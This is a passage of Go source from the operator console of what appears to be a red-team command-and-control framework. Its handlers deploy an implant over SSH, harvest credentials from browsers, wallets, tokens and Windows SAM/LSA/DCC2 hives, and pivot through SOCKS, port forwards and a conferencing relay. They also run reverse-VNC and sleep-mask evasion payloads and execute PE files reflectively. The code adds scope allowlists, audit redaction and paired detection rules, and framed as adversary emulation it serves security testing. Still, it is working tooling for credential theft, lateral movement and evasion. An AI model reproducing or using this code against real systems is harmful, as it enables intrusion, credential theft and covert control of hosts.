			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Discover sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printDiscoverResults(resp)

	case "validate":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 3 {
			fmt.Printf("  %sUsage:%s validate %s<host[,host...]> <user> <password|key:/path/to/key>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %se.g.  validate 10.0.0.5,10.0.0.6 root hunter2%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      validate 10.0.0.5:2222 admin key:/home/user/.ssh/id_rsa%s\n", tui.Gray, tui.Reset)
			return
		}
		validateCmd := "validate " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Validating SSH creds against %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			// NB: never log the secret — record only the target(s) and user.
			auditLog.Log(audit.EventCommandSent, peer, "validate "+args[0], "user="+args[1])
		}
		cmdID, err := client.Send("send", peer, validateCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Validate sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printValidateResults(resp)

	case "deploy":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 4 {
			fmt.Printf("  %sUsage:%s deploy %s<host> <user> <password|key:/path> scope=<cidr,host,...> [dir=<path>]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %se.g.  deploy 10.0.0.5 root hunter2 scope=10.0.0.0/24%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      deploy 10.0.0.5:2222 admin key:/root/.ssh/id_rsa scope=10.0.0.5 dir=/dev/shm%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sscope= is mandatory (default-deny); the target must fall within it.%s\n", tui.Dim, tui.Reset)
			return
		}
		deployCmd := "deploy " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Deploying rascal to %s%s%s via %s (operator-driven, single target)...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			// NB: never log the secret. Record only the target and user.
			auditLog.Log(audit.EventCommandSent, peer, "deploy "+args[0], "user="+args[1])
		}
		cmdID, err := client.Send("send", peer, deployCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Deploy sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printDeployResults(resp)

	case "harvest":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		// Surface the OpSec cost of the loud/full options before sending.
		loud := false
		silph := false
		full := false
		stealer := false
		for _, a := range args {
			switch strings.ToLower(a) {
			case "browser", "registry", "all", "browser=true", "registry=true", "all=true",
				"wallets", "wallet", "tokens", "token", "files", "filesweep", "bundle":
				loud = true
			case "stealer", "profile=stealer":
				loud, stealer = true, true
			case "sam", "lsa", "dcc2", "secrets",
				"sam=true", "lsa=true", "dcc2=true", "secrets=true":
				silph = true
			case "dpapi", "dpapi=true":
				loud = true
			case "full", "full=true":
				full = true
			}
		}
		if stealer {
			fmt.Println(tui.Warn("Infostealer-TTP emulation (stealer profile): browser+wallets+tokens+file-sweep in ONE loud run — HIGH aggregate signal. Adversary-emulation only; stores are located + exfiltrated encrypted for OFFLINE analysis (paired detection/sigma/infostealer_*.yml)."))
			recordLoudOp("harvest stealer-profile emulation on " + peer)
		}
		if loud {
			fmt.Println(tui.Warn("Loud collector requested (browser/registry/wallets/tokens/files/dpapi): EDR-visible; stores/artifacts are exfiltrated encrypted for offline decrypt (DPAPI artifacts decrypt with the controller " + tui.Cmd("dpapi") + tui.Yellow + " command)."))
			recordLoudOp("harvest browser/registry/stealer/dpapi collectors on " + peer)
		}
		if silph {
			fmt.Println(tui.Warn("SILPH SAM/LSA/DCC2 requested: HIGH-signal, SYSTEM-privileged hive read (T1003.002/004/005). Recovered hashes/DCC2 still need offline cracking. Windows-only live extraction."))
			recordLoudOp("harvest sam/lsa/dcc2 (SYSTEM hive read) on " + peer)
		}
		if full {
			fmt.Println(tui.Warn("full: raw secret material will be returned in cleartext (over the wire and into controller memory)."))
			recordLoudOp("harvest full (cleartext material) on " + peer)
		}
		harvestCmd := strings.TrimSpace("harvest " + strings.Join(args, " "))
		fmt.Printf("  %s⟳%s Harvesting local credentials on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			// Record only the options, never any harvested material.
			auditLog.Log(audit.EventCommandSent, peer, "harvest", "opts="+strings.Join(args, ","))
		}
		cmdID, err := client.Send("send", peer, harvestCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Harvest sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printHarvestResults(resp)

	case "kill", "purge":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		label := "Shutting down"
		if cmd == "purge" {
			label = "Purging (binary removal + shutdown)"
		}
		fmt.Printf("  %s⟳%s %s %s...\n", tui.Yellow, tui.Reset, label, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, cmd, "kill-switch triggered")
		}
		cmdID, err := client.Send("send", peer, cmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Println(tui.Ok(resp))

	case "upload", "download":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 2 {
			if cmd == "upload" {
				fmt.Println("Usage: upload <local_path> <remote_path>")
			} else {
				fmt.Println("Usage: download <remote_path> <local_path>")
			}
			return
		}
		if auditLog != nil {
			evType := audit.EventFileUpload
			if cmd == "download" {
				evType = audit.EventFileDownload
			}
			auditLog.Log(evType, peer, cmd, strings.Join(args, " "))
		}
		sendArgs := append([]string{peer, cmd}, args...)
		resp, _ := client.Send("send", sendArgs...)
		if resp != "" {
			fmt.Println(resp)
		}

	case "persist":
		// install/remove/reconfigure/discover/ledger are handled
		// console-side through pkg/persist (Ruling R57); probe and the
		// rest of the implant's own verb set still forward straight to
		// the peer, unchanged. See controller/persist_ops.go.
		runPersist(args)

	case "rly":
		// Deliver the relay capability to the selected peer's host as a sibling
		// process, or read/close what is already there.
		//
		// `deliver` gets a LOUD warning before it is sent, like `dllhunt
		// --verify-load` and `bootstage deploy`: the thing it creates is a
		// second process on the target holding a sustained TLS session to a
		// conferencing relay, which is the strongest signal this feature
		// produces — and whose paired rule
		// (detection/sigma/teams_relay_sibling_process.yml) now ships beside
		// it with its false-positive rate unmeasured, which is what the
		// printed warning says. The
		// warning is printed rather than gated behind a confirmation because
		// the scope allowlist is already mandatory on the agent side and a
		// second latch over the same decision reads as ceremony.
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		// `rly step` is the GUIDED surface and it is CONTROLLER-SIDE: it records
		// four operator decisions and renders the posture they amount to, so it
		// is handled before the dispatch below and never relayed to the agent
		// (which has no `step` verb and would answer with a usage error).
		//
		// IT IS HANDLED BEFORE THE "no peer selected" GUARD BELOW, which the
		// other three verbs need and this one must not have: step 1 IS choosing
		// the peer. A guided sequence whose first decision is the peer, that
		// cannot be opened until a peer has been chosen, contradicts itself —
		// so bare `rly step` reads without a selection and `rly step 1 <peerID>`
		// names one outright. Only `rly step 1 .` needs the selection, and its
		// own refusal says so, which is more useful than the generic one.
		//
		// It still goes through redactCommandForQueue for the audit line. A step
		// value cannot plausibly be a credential, but routing a new `rly`
		// subcommand around that mask is the hazard four rounds of work on
		// redactRlyCommand were spent on, so the line takes the same path every
		// other `rly` line takes.
		if len(args) > 0 && args[0] == "step" {
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, redactCommandForQueue("rly "+strings.Join(args, " ")), "")
			}
			out, serr := rlyGuide.run(peer, args, replRlyPeerRead)
			if serr != nil {
				fmt.Println(tui.Err(wrapTo(serr.Error(), 92, "  ")))
				return
			}
			fmt.Print(out)
			return
		}

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			// The pointer at `rly step` is substituted ONCE: tui.Cmd already
			// carries the words with their colour, so repeating them as a
			// literal here renders `rly steprly step` — which is what shipped,
			// invisibly, because the ANSI reset sat between the two copies.
			fmt.Printf("  %sUsage:%s rly %sdeliver|status|close|step%s  (start with %s; see %shelp rly%s)\n",
				tui.Yellow, tui.Reset, tui.Dim, tui.Reset, tui.Cmd("rly step"), tui.Dim, tui.Reset)
			return
		}
		if args[0] == "deliver" {
			fmt.Println(tui.Warn("rly deliver starts a SECOND PROCESS on the target: a child of the implant " +
				"holding a sustained TLS session to a conferencing relay. That parent/child shape is the " +
				"loudest artefact this feature produces; its paired detection rule ships with this " +
				"capability and that rule's false-positive rate has never been measured. On Windows and " +
				"macOS the kit also lands on disk (`rly status` names the file, `rly close` removes it)."))
		}
		rlyCmd := "rly " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Running rly %s%s%s on %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			// REDACTED, like the secret-bearing commands above. `rly` has no
			// fixed credential position — an operator can type `--arg -psk
			// --arg <secret>` — and the agent refuses that flag, but the
			// refusal happens on the AGENT and this line is written first. The
			// audit log is a persisted artefact, so the mask goes here.
			auditLog.Log(audit.EventCommandSent, peer, redactCommandForQueue(rlyCmd), "")
		}
		cmdID, err := client.Send("send", peer, rlyCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		// A kit is tens of megabytes and `--from` streams it over the mesh
		// before the sibling starts, so the wait is longer than bootstage's.
		resp, err := client.WaitAsync(cmdID, 180*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Command sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "bootstage":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s bootstage %sstatus|deploy|restore%s  (see %shelp bootstage%s)\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset, tui.Dim, tui.Reset)
			return
		}
		bootstageCmd := "bootstage " + strings.Join(args, " ")
		fmt.Printf("  %s⟳%s Running bootstage %s%s%s on %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, bootstageCmd, "")
		}
		cmdID, err := client.Send("send", peer, bootstageCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Command sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "intel", "feeds":
		// 📡 Threat-intel feeds. Same pkg/intelfeed the Recon card's Intel Feeds
		// tab drives, so the terminal and the console cannot disagree about the
		// corpus or about what a refresh did.
		out, err := runIntelOp(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Print(out)

	case "route", "raccroute":
		// 🦝 RaccoonRoute — the pivot planner. Routes through the same runRouteOp the web
		// card uses, so the two cannot disagree about a chain.
		out, err := runRouteOp(args)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		fmt.Print(out)

	case "forward":
		// Like socks, the forward listener lives in the OPERATOR's own rascal:
		// the point is a local port that a real client (mstsc, xfreerdp) can be
		// pointed at, so it has to be on the operator's machine.
		if len(args) < 1 {
			printCommandHelp("forward")
			return
		}
		// The exit-peer insertion is shared with the web console's /api/exec
		// dispatch: one copy, because two would drift and the two surfaces would
		// disagree about what a selected peer means.
		mu.RLock()
		sel := selectedPeer
		mu.RUnlock()
		fwdCmd, fwdErr := localOperatorCommand("forward "+strings.Join(args, " "), sel)
		if fwdErr != nil {
			fmt.Println(tui.Warn(fwdErr.Error()))
			return
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, "local", fwdCmd, "")
		}
		lid, _ := client.Send("id")
		if lid == "" {
			fmt.Println(tui.Err("Cannot reach local rascal"))
			return
		}
		fcid, ferr := client.Send("send", lid, fwdCmd)
		if ferr != nil {
			fmt.Println(tui.Err(ferr.Error()))
			return
		}
		if fcid == "" {
			return
		}
		if fresp, werr := client.WaitAsync(fcid, 15*time.Second); werr == nil {
			if fresp != "" {
				fmt.Println(fresp)
			}
		} else if werr.Error() == "timeout" {
			fmt.Printf("  %s[%s]%s forward command sent.\n", tui.Gray, fcid, tui.Reset)
		} else {
			fmt.Println(tui.Err(werr.Error()))
		}

	case "socks":
		// SOCKS proxy runs LOCALLY on the operator's rascal
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if len(args) < 1 {
			printCommandHelp("socks")
			return
		}

		// Same shared insertion as `forward` and as the web console: a selected
		// peer means the EXIT for both commands, and one copy of that rule is the
		// only way the surfaces cannot disagree.
		socksCmd, socksErr := localOperatorCommand("socks "+strings.Join(args, " "), peer)
		if socksErr != nil {
			fmt.Println(tui.Warn(socksErr.Error()))
			return
		}
		// Derived from the line that is actually SENT, so the proxy bookkeeping
		// below cannot describe a different command than the one that ran.
		socksArgs := strings.Fields(socksCmd)[1:]
		if len(socksArgs) == 0 {
			printCommandHelp("socks")
			return
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, "local", socksCmd, "")
		}

		localID, _ := client.Send("id")
		if localID == "" {
			fmt.Println(tui.Err("Cannot reach local rascal"))
			return
		}
		cmdID, err := client.Send("send", localID, socksCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 15*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s SOCKS command sent.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}
		// Track the proxy so the external-tool runner (`!`, nxc, gopacket, cme)
		// knows the port/route. Best-effort, controller-local — not a liveness probe.
		if socksArgs[0] == "start" && strings.Contains(resp, "started on") {
			noteSocksStarted(resp, socksArgs)
		} else if socksArgs[0] == "stop" {
			noteSocksStopped()
		}

	case "iwa":
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s\n", tui.Yellow, tui.Reset)
			fmt.Printf("    iwa deploy <path_to_.swbn>   Launch headless IWA with CDP\n")
			fmt.Printf("    iwa exec <js_expression>     Execute JS in IWA context\n")
			fmt.Printf("    iwa navigate <url>           Navigate IWA to URL\n")
			fmt.Printf("    iwa status                   Show session status\n")
			fmt.Printf("    iwa stop                     Stop IWA session\n")
			return
		}
		switch args[0] {
		case "deploy":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: iwa deploy <path_to_.swbn>"))
				return
			}
			if iwaSession != nil {
				fmt.Println(tui.Warn("IWA session already running. Stop it first with " + tui.Cmd("iwa stop")))
				return
			}
			swbnPath := args[1]
			if _, err := os.Stat(swbnPath); err != nil {
				fmt.Println(tui.Err("Cannot read .swbn file: " + err.Error()))
				return
			}
			fmt.Printf("  %s⟳%s Launching headless IWA from %s...\n", tui.Yellow, tui.Reset, swbnPath)
			sess, err := tunnel.NewIWASession(swbnPath)
			if err != nil {
				fmt.Println(tui.Err("IWA launch failed: " + err.Error()))
				return
			}
			iwaSession = sess
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, "local", "iwa deploy "+swbnPath, fmt.Sprintf("port=%d pid=%d", sess.Port, sess.Process.Pid))
			}
			fmt.Printf("  %s✓%s IWA session started (PID %d, CDP port %d)\n", tui.Green, tui.Reset, sess.Process.Pid, sess.Port)
		case "exec":
			if iwaSession == nil {
				fmt.Println(tui.Warn("No IWA session running. Deploy first with " + tui.Cmd("iwa deploy <swbn>")))
				return
			}
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: iwa exec <javascript_expression>"))
				return
			}
			expr := strings.Join(args[1:], " ")
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			result, err := iwaSession.Execute(ctx, expr)
			cancel()
			if err != nil {
				fmt.Println(tui.Err("JS exec: " + err.Error()))
				return
			}
			fmt.Println(result)
		case "navigate":
			if iwaSession == nil {
				fmt.Println(tui.Warn("No IWA session running"))
				return
			}
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: iwa navigate <url>"))
				return
			}
			ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
			err := iwaSession.CDP.NavigateTo(ctx, args[1])
			cancel()
			if err != nil {
				fmt.Println(tui.Err("Navigate: " + err.Error()))
				return
			}
			fmt.Println("  Navigated to " + args[1])
		case "status":
			if iwaSession == nil {
				fmt.Println("  IWA: not running")
			} else {
				fmt.Printf("  IWA: %s\n", iwaSession.Status())
			}
		case "stop":
			if iwaSession == nil {
				fmt.Println("  IWA: not running")
				return
			}
			iwaSession.Close()
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, "local", "iwa stop", "")
			}
			iwaSession = nil
			fmt.Println("  IWA session stopped")
		default:
			fmt.Println(tui.Err("Unknown iwa subcommand: " + args[0]))
		}

	case "vncbof":
		// In-memory RFB/VNC server BOF — no vncserver binary hits the target disk.
		if len(args) < 4 {
			fmt.Printf("  %sUsage:%s vncbof <linux|linux-arm64|windows> <connect|bind> <host> <port> [bind-wait-secs]\n", tui.Yellow, tui.Reset)
			fmt.Printf("    connect: reverse-VNC to a listening viewer (e.g. %svncviewer -listen%s on <host>:<port>)\n", tui.Cyan, tui.Reset)
			fmt.Printf("    bind:    listen on the target at <host>:<port> for an inbound viewer\n")
			fmt.Printf("    bind-wait-secs: how long bind mode waits for a viewer before giving up (default %d).\n", vncbof.BindWaitDefault)
			fmt.Printf("      It is bounded because a running BOF holds the implant's ONLY BOF slot —\n")
			fmt.Printf("      an unbounded wait silently blocks every later BOF on that host.\n")
			return
		}
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		vos, varch := vncbofOSArch(args[0])
		vport := 0
		fmt.Sscanf(args[3], "%d", &vport)
		vwait := 0
		if len(args) > 4 {
			fmt.Sscanf(args[4], "%d", &vwait)
		}
		payload, perr := vncbof.BuildPayloadWait(vos, varch, args[1], args[2], vport, vwait)
		if perr != nil {
			fmt.Println(tui.Err(perr.Error()))
			return
		}
		fmt.Printf("  %s⟳%s Sending in-memory VNC server BOF (%s/%s, %s %s:%d) to %s...\n",
			tui.Yellow, tui.Reset, vos, varch, args[1], args[2], vport, tui.Peer(peer))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "vncbof "+args[0]+" "+args[1],
				fmt.Sprintf("host=%s port=%d", args[2], vport))
		}
		cmdID, err := client.Send("send", peer, payload)
		if err != nil {
			fmt.Println(tui.Err("Sending BOF: " + err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 30*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("[cmd:%s] VNC BOF sent. It runs until the viewer disconnects; output appears asynchronously.\n", cmdID)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "sleepmask":
		// ADV-1 Ekko-style sleep-mask BOF — masks a caller-supplied region (RW +
		// RC4 + RX) on a timer-queue worker while the caller parks; Windows-x64
		// only. With no region args it runs the self-verifying test mode.
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		base := ""
		size, sleepMs := 0, 1000
		if len(args) >= 1 {
			base = args[0]
		}
		if len(args) >= 2 {
			fmt.Sscanf(args[1], "%d", &size)
		}
		if len(args) >= 3 {
			fmt.Sscanf(args[2], "%d", &sleepMs)
		}
		payload, perr := sleepmaskbof.BuildPayload("windows", "x64", base, size, sleepMs)
		if perr != nil {
			fmt.Println(tui.Err(perr.Error()))
			return
		}
		mode := "self-test"
		if base != "" {
			mode = "region " + base
		}
		fmt.Printf("  %s⟳%s Sending sleep-mask BOF (%s, %d ms) to %s...\n",
			tui.Yellow, tui.Reset, mode, sleepMs, tui.Peer(peer))
		fmt.Printf("    %sHonest scope:%s masks ONLY the target region — the Go runtime image, stacks and heap stay RX-mapped.\n", tui.Cyan, tui.Reset)
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "sleepmask "+mode,
				fmt.Sprintf("size=%d sleep_ms=%d", size, sleepMs))
		}
		cmdID, err := client.Send("send", peer, payload)
		if err != nil {
			fmt.Println(tui.Err("Sending BOF: " + err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 30*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("[cmd:%s] sleep-mask BOF sent; output appears asynchronously.\n", cmdID)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "armory":
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s\n", tui.Yellow, tui.Reset)
			fmt.Printf("    armory list [filter]          List available BOFs\n")
			fmt.Printf("    armory search <query>         Search BOFs by name/description/tag\n")
			fmt.Printf("    armory info <name>            Show BOF details\n")
			fmt.Printf("    armory refresh                Reload armory indices (incl. remote)\n")
			fmt.Printf("    armory exec <name> [args]     Execute a BOF on selected peer (immediate); `-- <typed args>` to pack\n")
			fmt.Printf("    armory push <name>            Preload a BOF on the peer without exec (deferred; returns cache id)\n")
			fmt.Printf("    armory run <id> [entry] [b64] Execute a previously pushed BOF from cache (no re-transfer); `-- <typed args>` to pack\n")
			fmt.Printf("      %spacker:%s bare token=string, z:str i:int32 s:int16 b64:<b64> file:<path>; `--` opt-in (else legacy base64 token)\n", tui.Gray, tui.Reset)
			fmt.Printf("    armory install <name>         Download a remote BOF to local cache\n")
			fmt.Printf("    armory sources                List configured armory sources\n")
			fmt.Printf("    armory add <name> <url>       Add a remote armory source\n")
			fmt.Printf("    armory remove <name>          Remove an armory source\n")
			fmt.Printf("    armory serve [host:port]      Start the Private Armory Server (loopback)\n")
			fmt.Printf("    armory serve stop             Stop the Private Armory Server\n")
			fmt.Printf("  %sBOF-PE:%s a full native PE (EXE/DLL) added to the armory (kitgen armory add) is\n", tui.Gray, tui.Reset)
			fmt.Printf("    stored/signed/cached/exec'd like a COFF BOF but detonated reflectively (bof.RunPE,\n")
			fmt.Printf("    T1620) — auto-detected from MZ magic, no entry func needed.\n")
			return
		}
		switch args[0] {
		case "list":
			filterStr := ""
			if len(args) > 1 {
				filterStr = strings.Join(args[1:], " ")
			}
			var entries []armory.Entry
			if filterStr != "" {
				entries = armoryIndex.Search(filterStr)
			} else {
				entries = armoryIndex.List("", "")
			}
			if len(entries) == 0 {
				fmt.Println("  No BOFs found")
				return
			}
			fmt.Printf("  %s%-24s %-10s %-6s %-6s %-12s %s%s\n",
				tui.Gray, "NAME", "SOURCE", "ARCH", "OS", "FORMAT", "DESCRIPTION", tui.Reset)
			for _, e := range entries {
				cached := " "
				if e.Cached {
					cached = "*"
				}
				desc := e.Description
				if len(desc) > 40 {
					desc = desc[:37] + "..."
				}
				fmt.Printf("  %s%-24s %-10s %-6s %-6s %-12s %s\n",
					cached, e.Name, e.Source, e.Arch, e.OS, e.Format, desc)
			}
			fmt.Printf("\n  %s%d BOFs (%d unique names), * = cached%s\n",
				tui.Gray, len(entries), armoryIndex.UniqueNames(), tui.Reset)

		case "search":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory search <query>"))
				return
			}
			query := strings.Join(args[1:], " ")
			entries := armoryIndex.Search(query)
			if len(entries) == 0 {
				fmt.Printf("  No BOFs matching %q\n", query)
				return
			}
			for _, e := range entries {
				fmt.Printf("  %-24s %s%-10s%s  %s\n", e.Name, tui.Gray, e.Source, tui.Reset, e.Description)
			}

		case "info":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory info <name>"))
				return
			}
			entry, ok := armoryIndex.Get(args[1])
			if !ok {
				fmt.Printf("  BOF %q not found\n", args[1])
				return
			}
			fmt.Printf("  Name:        %s\n", entry.Name)
			fmt.Printf("  Description: %s\n", entry.Description)
			fmt.Printf("  Author:      %s\n", entry.Author)
			fmt.Printf("  Source:      %s\n", entry.Source)
			fmt.Printf("  Arch:        %s\n", entry.Arch)
			fmt.Printf("  OS:          %s\n", entry.OS)
			fmt.Printf("  Format:      %s\n", entry.Format)
			fmt.Printf("  Entry:       %s\n", entry.EntryPoint)
			if entry.SHA256 != "" {
				fmt.Printf("  SHA256:      %s\n", entry.SHA256)
			}
			if len(entry.Tags) > 0 {
				fmt.Printf("  Tags:        %s\n", strings.Join(entry.Tags, ", "))
			}
			if len(entry.DependsOn) > 0 {
				fmt.Printf("  Depends:     %s\n", strings.Join(entry.DependsOn, ", "))
			}
			fmt.Printf("  Cached:      %v\n", entry.Cached)
			// Reference-catalog entries (e.g. Browser Attacks BOFs we don't
			// vendor) carry extra metadata: source repo, license, how to obtain.
			if ce, ok := armory.LookupCatalog(entry.Name); ok {
				fmt.Printf("  %s— catalog reference (not vendored) —%s\n", tui.Gray, tui.Reset)
				fmt.Printf("  Category:    %s\n", ce.Category)
				fmt.Printf("  Repo:        %s\n", ce.Repo)
				fmt.Printf("  License:     %s\n", ce.License)
				fmt.Printf("  Object:      %s  (drop into ~/.raccoons/bofs)\n", ce.ObjectName)
				fmt.Printf("  Usage:       %s\n", ce.Usage)
				fmt.Printf("  Detection:   %s\n", ce.Detection)
				fmt.Printf("  Notes:       %s\n", ce.Notes)
			}

		case "refresh":
			if err := armoryIndex.Refresh(); err != nil {
				fmt.Println(tui.Err("Refresh failed: " + err.Error()))
				return
			}
			fmt.Printf("  Armory refreshed: %d BOFs (%d unique)\n",
				armoryIndex.Count(), armoryIndex.UniqueNames())

		case "exec":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory exec <name> [base64_args] | -- <typed args…>  (z:str i:int s:short b64: file:; bare=string)"))
				return
			}
			mu.RLock()
			peer := selectedPeer
			mu.RUnlock()
			if peer == "" {
				fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
				return
			}

			bofName := args[1]
			data, entry, err := armoryIndex.Fetch(bofName)
			if err != nil {
				fmt.Println(tui.Err("Fetch BOF: " + err.Error()))
				return
			}

			sendData, signed := maybeSignBOF(data)
			b64Data := base64.StdEncoding.EncodeToString(sendData)
			ep := entry.EntryPoint
			if ep == "" {
				ep = "go"
			}
			kindNote := ""
			if entry.Format == armory.FormatPE {
				// BOF-PE: the rascal runs it reflectively (bof.RunPE), not as a COFF
				// object. The "entry" slot carries argv[0] (process self-name); args[2],
				// if present, is a base64 command line (see `armory` help).
				ep = entry.Name
				kindNote = tui.Gray + " BOF-PE/reflective" + tui.Reset
			}
			bofPayload := "bof " + b64Data + " " + ep
			// Args: `armory exec <name> [base64_args]` (legacy single token), or
			// `armory exec <name> -- <typed args…>` to have the controller pack the
			// BeaconData blob (bofpack.go). The entry point comes from the armory
			// index, so no entry token may precede "--".
			extra := args[2:]
			if sep := packSepIndex(extra); sep >= 0 {
				if sep != 0 {
